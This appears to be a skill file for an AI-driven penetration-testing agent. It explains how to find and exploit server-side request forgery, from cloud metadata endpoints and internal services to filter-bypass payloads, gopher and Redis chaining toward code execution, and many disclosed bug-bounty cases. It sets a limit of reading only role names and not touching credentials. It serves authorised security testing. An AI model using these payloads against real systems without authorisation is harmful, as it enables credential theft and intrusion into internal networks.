---
name: ssrf
description: SSRF testing for cloud metadata access, internal service discovery, and protocol smuggling
---

# SSRF

Server-Side Request Forgery enables the server to reach networks and services the attacker cannot. Focus on cloud metadata endpoints, service meshes, Kubernetes, and protocol abuse to turn a single fetch into credentials, lateral movement, and sometimes RCE.

Related: `webhooks` (webhook URLs and delivery logs as SSRF), `unsafe_api_consumption` (a fake upstream the target fetches, exposed with `cloudflared tunnel --url`), `parameter_pollution` (input placed into internal API calls).

## Attack Surface

**Scope**
- Outbound HTTP/HTTPS fetchers (proxies, previewers, importers, webhook testers)
- Non-HTTP protocols via URL handlers (gopher, dict, file, ftp, smb wrappers)
- Service-to-service hops through gateways and sidecars (envoy/nginx)
- Cloud and platform metadata endpoints, instance services, and control planes

**Direct URL Params**
- `url=`, `link=`, `fetch=`, `src=`, `webhook=`, `avatar=`, `image=`

**Indirect Sources**
- Open Graph/link previews, PDF/image renderers
- Server-side analytics (Referer trackers), import/export jobs
- Webhooks/callback verifiers

**Protocol-Translating Services**
- PDF via wkhtmltopdf/Chrome headless, image pipelines
- Document parsers, SSO validators, archive expanders

**Less Obvious**
- GraphQL resolvers that fetch by URL
- Background crawlers, repository/package managers (git, npm, pip)
- Calendar (ICS) fetchers

## High-Value Targets

### AWS

- IMDSv1: `http://169.254.169.254/latest/meta-data/` → `/iam/security-credentials/{role}`, `/user-data`
- IMDSv2: requires token via PUT `/latest/api/token` with header `X-aws-ec2-metadata-token-ttl-seconds`, then include `X-aws-ec2-metadata-token` on subsequent GETs
- If sink cannot set headers or methods, seek intermediaries that can
- ECS/EKS task credentials: `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`

### GCP

- Endpoint: `http://metadata.google.internal/computeMetadata/v1/`
- Required header: `Metadata-Flavor: Google`
- Target: `/instance/service-accounts/default/token`

### Azure

- Endpoint: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`
- Required header: `Metadata: true`
- MSI OAuth: `/metadata/identity/oauth2/token`

### Kubernetes

- Kubelet: 10250 (authenticated) and 10255 (deprecated read-only)
- Probe `/pods`, `/metrics`, exec/attach endpoints
- API server: `https://kubernetes.default.svc/`
- Authorization often needs service account token; SSRF that propagates headers/cookies may reuse them
- Service discovery: attempt cluster DNS names (`svc.cluster.local`) and default services (kube-dns, metrics-server)

### Internal Services

- Docker API: `http://localhost:2375/v1.24/containers/json` (no TLS variants often internal-only)
- Redis/Memcached: `dict://localhost:11211/stat`, gopher payloads to Redis on 6379
- Elasticsearch/OpenSearch: `http://localhost:9200/_cat/indices`
- Message brokers/admin UIs: RabbitMQ, Kafka REST, Celery/Flower, Jenkins crumb APIs
- FastCGI/PHP-FPM: `gopher://localhost:9000/` (craft records for file write/exec when app routes to FPM)

## Key Vulnerabilities

### Protocol Exploitation

**Gopher**
- Speak raw text protocols (Redis/SMTP/IMAP/HTTP/FCGI)
- Use to craft multi-line payloads, schedule cron via Redis, or build FastCGI requests

**File and Wrappers**
- `file:///etc/passwd`, `file:///proc/self/environ` when libraries allow file handlers
- `jar:`, `netdoc:`, `smb://` and language-specific wrappers (`php://`, `expect://`) where enabled

### Address Variants

- Loopback: `127.0.0.1`, `127.1`, `2130706433`, `0x7f000001`, `::1`, `[::ffff:127.0.0.1]`
- RFC1918/link-local: 10/8, 172.16/12, 192.168/16, 169.254/16
- Test IPv6-mapped and mixed-notation forms

### URL Confusion

- Userinfo and fragments: `http://internal@attacker/` or `http://attacker#@internal/`
- Scheme-less/relative forms the server might complete internally: `//169.254.169.254/`
- Trailing dots and mixed case: `internal.` vs `INTERNAL`, Unicode dot lookalikes

### Redirect Abuse

- Allowlist only applied pre-redirect: 302 from attacker → internal host
- Test multi-hop and protocol switches (http→file/gopher via custom clients)

### Header and Method Control

- Some sinks reflect or allow CRLF-injection into the request line/headers
- If arbitrary headers/methods are possible, IMDSv2, GCP, and Azure become reachable

## Bypass Techniques

**Address Encoding**
- Decimal, hex, octal representations of IP addresses
- IPv6 variants, IPv4-mapped IPv6, mixed notation

**DNS Rebinding**
- First resolution returns allowed IP, second returns internal target
- Use short TTL DNS records under attacker control

**URL Parser Differentials**
- Different parsing between allowlist checker and actual fetcher
- Exploit inconsistencies in scheme, host, port, path handling

**Redirect Chains**
- Initial URL passes allowlist, redirect targets internal host
- Protocol downgrade/upgrade through redirects

## Blind SSRF

- Use OAST (DNS/HTTP) to confirm egress. `interactsh-client -v` (running
  in the sandbox) gives you a unique `*.oast.fun` domain; embed it in
  the URL parameter and watch the interactsh stdout for the inbound
  DNS/HTTP hit. Each invocation yields a fresh domain — restart between
  payloads if you need to correlate hits to a specific request.
- Derive internal reachability from timing, response size, TLS errors, and ETag differences
- Build a port map by binary searching timeouts (short connect/read timeouts yield cleaner diffs)

## Chaining Attacks

- SSRF → Metadata creds → cloud API access (list buckets, read secrets)
- SSRF → Redis/FCGI/Docker → file write/command execution → shell
- SSRF → Kubelet/API → pod list/logs → token/secret discovery → lateral movement

## Testing Methodology

1. **Identify surfaces** - Every user-influenced URL/host/path across web/mobile/API and background jobs
2. **Establish oracle** - Quiet OAST DNS/HTTP callbacks first
3. **Internal addressing** - Pivot to loopback, RFC1918, link-local, IPv6, hostnames
4. **Protocol variations** - Test gopher, file, dict where supported
5. **Parser differentials** - Test across frameworks, CDNs, and language libraries
6. **Redirect behavior** - Single-hop, multi-hop, protocol switches
7. **Header/method control** - Can you influence request headers or HTTP method?
8. **High-value targets** - Metadata, kubelet, Redis, FastCGI, Docker, Vault, internal admin panels

## False Positives

- Client-side fetches only (no server request)
- Strict allowlists with DNS pinning and no redirect following
- SSRF simulators/mocks returning canned responses without real egress
- Blocked egress confirmed by uniform errors across all targets and protocols
- OAST callbacks where the source IP matches the tester's machine, not the server — the browser or a client-side fetch made the request, not the backend

## Pro Tips

1. Prefer OAST callbacks first; then iterate on internal addressing and protocols
2. Test IPv6 and mixed-notation addresses; filters often ignore them
3. Observe library/client differences (curl, Java HttpClient, Node, Go); behavior changes across services and jobs
4. Redirects are leverage: control both the initial allowlisted host and the next hop
5. Metadata endpoints require headers/methods; verify if your sink can set them or if intermediaries add them
6. Use tiny payloads and tight timeouts to map ports with minimal noise
7. When responses are masked, diff length/ETag/status and TLS error classes to infer reachability
8. Chain quickly to durable impact (short-lived tokens, harmless internal reads) and stop there

## Probe → signal

Every URL-ish input: webhooks, avatar/import-from-URL, PDF/screenshot
generators, link previews, OAuth/OIDC discovery URLs, XML/SVG fetchers, file
converters, "test connection" buttons, headers (`X-Forwarded-Host`, `Referer`)
consumed by back ends.

| Probe | Vulnerable signal |
|---|---|
| `http://<id>.oast.<host>/` from `interactsh-client` | DNS and/or HTTP hit from the target's IP space — server-side fetch confirmed (blind SSRF) |
| Same with `https://` and an unusual port (`:8443`) | egress rules / protocol support mapped |
| `http://127.0.0.1:<port>/`, `http://localhost/` | response differs from a closed-port baseline (body, length, timing) — internal reach |
| `http://169.254.169.254/latest/meta-data/` (AWS; IMDSv1), `http://metadata.google.internal/computeMetadata/v1/` + `Metadata-Flavor: Google` (only if you control headers), Azure `/metadata/instance?api-version=2021-02-01` + `Metadata: true` | metadata content in the response → stop at the role/account name |
| Blocklist bypasses: `2130706433`, `0x7f000001`, `0177.0.0.1`, `127.1`, `[::1]`, `[::ffff:127.0.0.1]`, `localtest.me`, your domain → 127.0.0.1, `http://a@127.0.0.1`, `http://127.0.0.1#@allowed.com` | filter defeated |
| Redirect: your server `302 → http://169.254.169.254/` | fetcher follows redirects past the allowlist check |
| DNS rebinding (`vulnerabilities/dns_rebinding`) | allowlist checked at resolve time only |
| Scheme switch: `file:///etc/hostname`, `gopher://127.0.0.1:6379/_INFO`, `dict://` | file read or protocol smuggling to internal services |
| Response vs blind | full body echoed vs only status/time — determines impact path |

For blind SSRF, map internal services by timing/status differences on a small
port list (80, 443, 6379, 8080, 9200, 2375, 10250) against one host — not a scan.

## Real-world patterns

`search_disclosed_reports(query="ssrf <feature>", vuln_class="ssrf")`, e.g. `query="pdf"`, `query="webhook"`, `query="import url"`:

- HackerOne #2262382 — SSRF via Analytics Reports ($25,000).
- GitLab #826361 — SSRF on project import via `remote_attachment_url` ($10,000); #632101 — SSRF mitigation bypass; #398799 — unauthenticated blind SSRF in OAuth Jira controller.
- Shopify #341876 — SSRF in Exchange leading to root on all instances.
- Snapchat #530974 — JavaScript-based SSRF exfiltrating Google metadata.
- Reddit #1960765 — blind SSRF to internal services in a Matrix preview API.
- Slack #333419 — TURN server proxying to internal network and metadata.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Remote URL fields in imports.** Hidden model fields (`remote_attachment_url`, `import_url`) honoured during import.
- **Link previews and unfurlers.** Chat and social link-preview endpoints fetch arbitrary URLs and return page titles (internal enumeration).
- **Integration and OAuth callbacks.** Integration setup endpoints (issue trackers, chat apps) that fetch user-supplied server URLs, often unauthenticated.
- **Infrastructure features.** Error trackers with source scraping enabled, TURN/STUN media relays proxying to internal ranges, webhooks, GraphQL arguments named `source`/`url`.
- **Resolver quirks.** Hostname handling bugs in runtimes (long names truncated, DNS lookups that disagree with validation).

## Proof standard (Baz)

- Blind: interactsh log entry (unique subdomain per injection point) with the target's source IP and timestamp — `exploitation/blind_oob_exploitation`.
- Internal reach: the internal response (or a clear differential) next to a closed-port baseline.
- Metadata: show the IAM role / service-account **name** only; never fetch or use credentials (`exploitation/post_exploitation`).
- `evidence_steps`: the triggering request with `expect` on the internal marker.
- Say which parts you control (scheme, host, port, path, headers, method) and whether redirects are followed — that decides what is reachable.

## Triage reality

- Low/none: DNS-only pingback from a link-preview bot or email scanner (check the source ASN), SSRF to arbitrary *external* hosts with no internal reach, open "fetch any URL" features documented as such.
- High/critical: internal service response, cloud metadata role, internal admin panels, chaining to RCE (Redis/gopher, Docker API, kubelet).
## Tells from disclosed reports
- **Full-response SSRF pays most:** import-from-URL and "import as docs" (Dropbox via Google Drive $17.5k, Lark $5k), analytics or report generators (HackerOne $25k), file-storage proxies (`/api/file-storage?url=`).
- **URL-shaped model fields set through import:** `remote_attachment_url` (GitLab $10k), `httpUrlToRepo` accepting `file://` ($22k). Look for every field that is later fetched.
- **Third-party features you can reach:** Sentry source-code scraping with a DSN found in the CSP header ($3.5k), TURN servers relaying to internal addresses and metadata (Slack $3.5k), Matrix `preview_url` returning `og:title`.
- **Renderers fetch for you:** PDF generators, Office thumbnails (Slack $4k), FFmpeg HLS, SVG/XXE, wkhtmltopdf.
- **Filter bypasses that worked:** 301 redirect to internal, IP formatting, IPv4-mapped IPv6 (Cloudflare $7.5k), DNS rebinding.
- **Blind SSRF needs a channel back** (title, status, size, timing, image dimensions) to show internal reach, or it's usually closed as low.
- **Cloud metadata is the prize** when reachable (HelloSign AWS keys $4.9k). On serverless (Lambda) the credentials sit in env vars instead.
- **Allow-lists that only check "contains".** DuckDuckGo's `/iu/?u=` accepted any URL containing `yimg.com`, so `http://127.0.0.1:22/?yimg.com` passed. Put the allowed host in the query, fragment, userinfo (`allowed.com@evil`) or a subdomain (`allowed.com.evil.tld`) before anything cleverer.
- **Validate-then-resolve-again (TOCTOU).** GitLab's `UrlBlocker` resolved the host to check it, then `HTTP` resolved it again to fetch. A DNS name that alternates between a public and an internal IP (rebinding service, TTL 0) wins the second lookup.
- **URLs hidden in encodings and formats:** a base64 path segment (`/ro/<b64 url>/x.js`, Evernote, which also took `file:///…#.js` to satisfy a `.js` suffix check); SVG `fill="url(https://x/#a)"` and `<image href>` (Rockstar emblem editor, fragment required); a `.png` filename with `Content-Type: image/svg+xml` processed before the type check (Shopify); an export parameter (`/game/export/<id>?players=<url>`, Lichess).
- **Redirect from your own server to the target.** Slack slash commands followed `Location: http://[::]:22/` past their filters. Gopher redirects turn a GET-only fetcher into SMTP or Redis writes (`Location: gopher://host:25/_HELO…`, PlayStation image renderer).
- **Chain fetchers.** A PlayStation banner service was only reachable internally; a first SSRF reached it, and its own `backplate=` URL (PhantomJS) read `file://`. When an SSRF reaches an internal host, look for that host's own URL parameters.
- **Windows targets leak NTLM.** A UNC path (`\\attacker\share`, `file://attacker/share`) in an ImageMagick, Apache-on-Windows (CVE-2024-38472, CVE-2024-40898) or Office fetch sends the service account's NTLMv2 hash to a Responder listener.
- **Config injection that becomes SSRF.** GitLab import URLs let attackers set `http.<url>.proxy` in git config. Any feature that writes user input into a tool's config (git, curl `-K`, wget rc, npm `.npmrc`) may set a proxy or a URL.
- **`X-Forwarded-Host` used to build the backend fetch** (Slack files, with an `@` suffix to beat the host check). Send it on file, avatar and export endpoints and watch your listener.
- **Unescaped input in an error string that becomes HTML for a PDF library.** Break out of the text with markup and the PDF engine fetches your URL or `file://` (HackerOne analytics reports, $25k; also stored billing-address fields in invoice PDFs, Semrush #2077985; form-driven PDF with JS, DoD #1628209). Inject `<iframe src>`/`<img src>`/`<script>` into every field that ends up in a rendered document.
- **Headless-browser renderers give you JS.** Use `window.location` instead of iframes when X-Frame-Options blocks them, and sync XHR to read responses (Shopify #341876, Snapchat #530974). For GCP use `/computeMetadata/v1beta1/` (no `Metadata-Flavor` needed) and `?alt=json`; older stacks also accept `X-Google-Metadata-Request: True`.
- **Browser-side rebinding in a renderer.** If the renderer pins DNS only once, serve a slow-loading page that keeps the tab alive until the record flips, then read metadata from JS (Snapchat #530974). Iframe `onload` timing also gives a JS port scanner against a screenshot endpoint (lemlist #783392).
- **Renderer with remote debugging.** A PDF/screenshot converter on headless Chrome often has `http://localhost:9222/json` open; it lists tabs and websocket URLs (h1-415 #781295).
- **Look at what your listener receives.** Screenshot and export services sent an internal token header (`X-ABS-App-Token`, Shopify #1067443) and a `Referer` naming the internal service (`stripe-export-service:8080`, Stripo #782979). Log every header, UA and Referer of inbound hits.
- **Host header drives the backend fetch.** Rails `*_url` helpers built from `Host` made the server POST to the attacker (GitLab #398799). A backend that fetches `${Host}/admin/api/graphql` leaked reverse-proxy-added headers such as `X-Shopify-Access-Token` (#429617). `Host: www.target:80@collab` reached collab (DoD #310036); swapping `Host` to internal vhost names on the main LB reached internal subdomains (Urban Company #1783015). Also try an absolute-URI request line `GET http://collab/ HTTP/1.1` (DoD #1704024).
- **Neutralise the appended path.** If the app adds `/api/...` to your base URL, end it with `?` or `#` (`http://169.254.169.254/latest/meta-data/?`, DoD #1628102; `resturl "http://x/#"` in k8s StorageClass, Kubernetes #776017).
- **Managed Kubernetes control plane features fetch for you.** StorageClass `glusterfs` `resturl`, `ValidatingWebhookConfiguration` URLs and aggregated API servers returning 30x are called from the vendor's control plane, with logs readable (Kubernetes #776017 $5k, #941178, #1544133). A 302 converts POST to GET, so you can reach GET-only internals.
- **Redirect status codes are not all handled.** Some filters re-check 301/302 but follow 303 (Omise #508459); a few clients keep following when the target is `0.0.0.0` or `http://0:6000/` via a shortener (Bitwarden #925527, Infogram #287496). Test 303, 307, 308 and shortener hops (tinyurl) separately.
- **Fetch-by-link then download.** Upload services that fetch a URL and store it (Uppy companion #891270, Concrete CMS #1364797) turn blind SSRF into full read: fetch internal URL, then download the saved file. Image proxies that require a real image only expose internal images.
- **Blocklist gaps to try by name.** `0.0.0.0`; link-local `169.254/16` and `fe80::/10` missing from homemade "private" checks (Basecamp #3445890); CGNAT `100.64/10` and Alibaba metadata `100.100.100.200`; NAT64 `64:ff9b::/96`, `64:ff9b:1::/48` (ssrf_filter #3634400); `metadata.google.internal` when only `.local` suffix is blocked (Nextcloud #1608039); trailing dot (`127.0.0.1.`) and double brackets `[[::1]]` against Smokescreen (Stripe #1410214, #1580495).
- **Resolver differentials hide the IP.** Ruby `Resolv.getaddresses` returns `[]` for `0177.1`, `0x7f.1`, `127.000.001`, so private_address_check passed (HackerOne #287245). PHP `filter_var` accepted enclosed alphanumerics `⑯⑨。②⑤④。⑯⑨｡②⑤④` (Nextcloud #1702864). Literal-IP-only checks fall to `nip.io`/`localtest.me` (Ghost #879803) and some apps never check post-resolve (Rocket.Chat #3393664).
- **Parser tricks that passed real allowlists.** `https://1:@127.0.0.1:\@@@@w.youtube.com/@https://www.youtube.com/` (Semrush #643622); `http://collab\@allowed.host` (State geonode #1747596; urlparse vs urllib3, wlc #3887969); `http://127.0.0.1:/?a=a.png` and `http://host/index.php/test.png` for extension checks (8x8 #1875484, Concrete #1364797); `?%0Ahttps://allowed/` with a leading LF defeating startsWith/contains (Search.gov #514224); fully URL-decoded input `http://127.0.0.1%2F.example.com` vs endsWith (curl CVE-2022-27780); fullwidth `＠` (U+FF20) in curl IDN (#4129950).
- **Allowlisted vendor subdomains.** A regex for `*.vendor.com` needs only an open redirect or user content host there (GitLab #1092230, i0.wp.com/Photon chain). Grafana's `/avatar/:hash` was URL-decoded into gravatar `d=`, pivoting through an open redirect to full read (GitLab #878779). Bundled third-party apps under the target (`/-/grafana`) bring their own SSRFs.
- **Proxy endpoints that echo Content-Type.** Fetching HTML you host through the target's proxy gives XSS on the main origin (DuckDuckGo `?u=https://audio.wordnik.com@raw.githubusercontent.com` $500, Flyte CORS proxy CVE-2022-24856). Check Content-Disposition/Type on every proxy response.
- **Validators that talk back are oracles.** A "test webhook/postback" button with distinct errors for open vs closed port (Exness #1832494); a failure email only for closed hosts (Mixmax #243277); Content-Length diffs (Stripo #738553); "metatags found" messages (Twitter cards #178184); event-subscription verifiers that print the response body on failure (Slack #386292, #381129 via redirect to `http://[::]:22`).
- **Credentials leak on the redirect.** Filter libraries forwarded `Authorization` to the redirect host (ssrf_filter #3642600) and image proxies passed auth headers on (Photon #204513). Rebinding via `Net::HTTP.start(hostname)` re-resolving (#3383095).
- **Header and secret fields in webhooks.** A webhook secret token with a newline wrote raw commands to Redis and queued a Sidekiq job for RCE (GitLab #299473); `git://` was missing from UrlBlocker plus CRLF to Redis (#441090). Test CRLF in every header-value or token field, and custom-header support on webhook/export features (Stripo).
- **Non-obvious sinks.** OIDC `request_uri`, `jwks_uri`, `logo_uri`, `sector_identifier_uri` (Keycloak CVE-2020-10770, MTN #1379080); web push subscription endpoints (Chaturbate #411865, phpBB #3608558); HTTP Signature `keyId` fetched pre-verification, unauthenticated (Nextcloud Circles #3303283); List-Unsubscribe one-click POST (Nextcloud mail #2902856); IMAP/SMTP/sieve/Jabber host fields in account setup (Nextcloud #1736390, #1746582, phpBB #1018568, banner via error); calendar subscription ICS URLs (Nextcloud #736867); Nextcloud push `proxyServer`; chatbot template variables that fetch (Streamlabs #1108418); status/health-check APIs (`/api/v1/http/default/raw?url=`, Elastic #1300585); ML endpoints taking `{"images":[...]}` (Lyst #206894); LRS/xAPI endpoints (DoD #1628102); payment-gateway test/simulator callbacks (Shopify #382612); WordPress `xmlrpc.php` `pingback.ping`, unauthenticated (DoD #1890719); icon fetchers with domain in the path (Bitwarden #913276); `type=file` input swapped to `type=url` (HackerOne #713).
- **Second-hop fetches skip validation.** Link previews validated the page URL but not `og:image` (LINE #1131608); oEmbed followed redirects unchecked (Rocket.Chat #3383079); Ghost oembed (#793704).
- **Diagram and media renderers.** PlantUML `!include http://169.254.169.254/` (GitLab #689245); Kroki; SVG to PNG converters via `xlink:href` fed from websocket data (Shopify hatchful #409701); FFmpeg HLS in `.avi` with an `#EXTM3U` playlist, trailing `\r\n` can break local file read (TikTok #1062888).
- **Stored fields rendered later.** CRM/Marketo form fields with `<img src>` fired 18-20 minutes later when staff opened lead emails (HackerOne #220009). Plant an OAST canary and wait.
- **Known-CVE SSRF in front of the target.** Exchange ProxyLogon CVE-2021-26855 (`X-AnonResource-Backend` cookie) and CVE-2022-41040 (`autodiscover/autodiscover.json?Email=autodiscover/autodiscover.json@outlook.com`, Acronis #1719719); Apache mod_proxy CVE-2021-40438 (`/?unix:AAAA...(~5000 A)|http://internal/`, Acronis #1370731); Solr `masterUrl` CVE-2021-27905; undici absolute pathname CVE-2022-35949; DNN ImageHandler CVE-2017-0929; PHP `parse_url` vs curl CVE-2017-7189; libuv truncation CVE-2024-24806.
- **Library edge cases.** curl `ipfs://` CID path traversal `..%2F..%2Fapi/v0/shutdown` hits the gateway admin API (#3366484); Node `--permission` bypass via `socketPath`/unix sockets (#3465156); curl Windows `file://host/share` UNC; urllib `#` in password (bpo-30500).
- **Shipped demo scripts.** Vendored test pages left public, e.g. csstidy `css_optimiser.php` (Nextcloud #1595006). Search for third-party demo files by path.
- **TURN credentials from the app.** The XMPP/websocket `type='turn'` response hands out TURN creds; the `stunner` tool then proxies to internal ranges (8x8 #843256).
- **AWS IMDS detail.** `identity-credentials/ec2/security-credentials/ec2-instance` exists even when no instance role is attached (DoD #1624140). CI runners reach metadata too: GitLab CI re-run hit DigitalOcean `/metadata/v1.json` (#369451), runner docker client followed redirects (#809248).
- **Local admin APIs via CSRF-style SSRF.** Loopback tools such as toxiproxy accept unauthenticated POSTs from a reachable fetch (Shopify #236349).
- **PDF HTML filters that strip `<iframe>` still miss nesting.** A packing-slip template filter let `<svg><style><h1/><iframe src=...>` through, so the PDF renderer fetched internal endpoints (Shopify #1115139). Try tags nested inside `svg`/`style` when the plain tag is removed.
- **Unicode compatibility chars normalised after the host check.** Node `url.parse("http://evil.c℀.victim.test/")` folds `℀` into `a/c`, so the real host is `evil.ca` with path `/c.victim.test`, even though a suffix allowlist saw `victim.test` (Node #678487). Try `℀`, `℅` and fullwidth forms inside hostnames.
- **MVC auto-routing exposes hidden fetchers.** CodeIgniter-style `/Class/method/arg1/arg2` reaches every public controller method, including URL-fetching helpers never linked from the UI (data.gov #895696, $300). Brute method names on such frameworks.
- **Retest "fixed" endpoints.** A `proxy-post?url=` fix could be defeated with trailing junk (Lab45 #978823); keep older bypass payloads in the retest list.
